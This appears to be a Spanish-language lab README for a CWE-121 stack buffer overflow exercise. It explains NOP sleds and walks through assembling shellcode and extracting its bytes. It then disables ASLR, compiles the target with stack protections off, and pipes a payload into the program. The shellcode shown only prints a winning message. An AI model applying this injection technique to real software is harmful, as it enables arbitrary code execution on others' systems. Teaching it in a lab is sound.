# CWE-121 Stack-based buffer overflow (with shellcode) #

Esta práctica ejemplifica la vulnerabilidad *desbordamiento de bufer basado en pila*, con un ataque *smash attack* usando *shellcode* que permite **ejecutar instrucciones que no existen en el código fuente del programa**.

## Prerequisitos ##

* Ubuntu Server 16 (32-bits)
* gcc
* nasm
* objcopy

## Análisis del problema ##

Tenemos como objetivo escribir "ganaste ...!", pero observe el código:

```c
if (cookie == 0x000d0a00)
{
    printf("you lost!\n");
}
```

El problema es que la dirección es `0x000` es un apuntador nulo, y `d0a00` representan caracteres ASCII no imprimibles, incluso si manipulamos la memoria, no es posible escribir en una dirección nula.

Manipular el registro EIP no es suficiente para escribir "ganaste ...!" pues la instrucción no existe en el código.

La estrategia de ataque involucra crear un programa o shellcode que imprima por salida estándar el mensaje ganador, inyectarlo en la pila y ejecutarlo.

Una dificultad a la hora de ejecutar el shellcode radica en saber exactamente en qué dirección de memoria se encuentra. Para evitar errarle por pocos bytes se usa como recurso la instrucción No-Op o NOP (No Operation instruction).

Cada NOP ocupa un byte (0x90 en Assembler) y es una instrucción que no hace nada, sólo avanza el contador del programa a la siguiente instrucción a ejecutar.

Si se agregan varias instrucciones NOP (formando un NOP sled o tobogán de NOPs que -sin hacer nada lleven hacia la ejecución del shellcode) y se modifica el flujo de ejecución para que salte allí, sabemos que eventualmente el shellcode se va a ejecutar.

Esto permite tener margen de error al definir la dirección de retorno y aumenta las chances de ejecutar el shellcode.

## Ejecutando la vulnerabilidad ##

Primero compile el shellcode en el instalador, asegurese de tener instalado `nasm`.

```bash
nasm -f elf shellcode.asm
```

Linkee el shellcode:

```bash
ld -N shellcode.o -o shellcode.out
```

Pruebe el shellcode, verifique si imprime el mensaje que preparo en el código assembler:

```bash
./shellcode.out
```

Si la salida es correcta ahora es momento de convertir el ensamblador en shellcode, utilice `objcopy` y `hexdump`:

```bash
objcopy -j .text -O binary shellcode.o shellcode.bin
hexdump -v -e '"\\" 1/1 "x%02x"' shellcode.bin; echo
```

La salida de hexdump deberá verse algo como esto:

```text
\xeb\x11\x59\xb0\x04\x31\xdb\x43\x31\xd2\xb2\x0e\xcd\x80\xb0\x01\x4b\xcd\x80\xe8\xea\xff\xff\xff\x67\x61\x6e\x61\x73\x74\x65\x20\x61\x62\x65\x6c\x21\x0b
```

Para imprimir su mensaje personalizado, simplemente sustuya el shellcode en el archivo payload.py

Desactive la protección de la pila

```bash
sudo sysctl -w kernel.randomize_va_space=0
```

Compile el programa:

```bash
gcc programa.c -o programa.out -fno-stack-protector -z execstack -ggdb -mpreferred-stack-boundary=2
```

Finalmente ejecute el programa y prueba la vulnerabilidad:

```bash
python payload.py | ./programa.out
```

Si tuvo exito, deberá ver una salida como esta:

```text
buf:  bffff5d4 cookie: bffff624
ganaste ...!
```
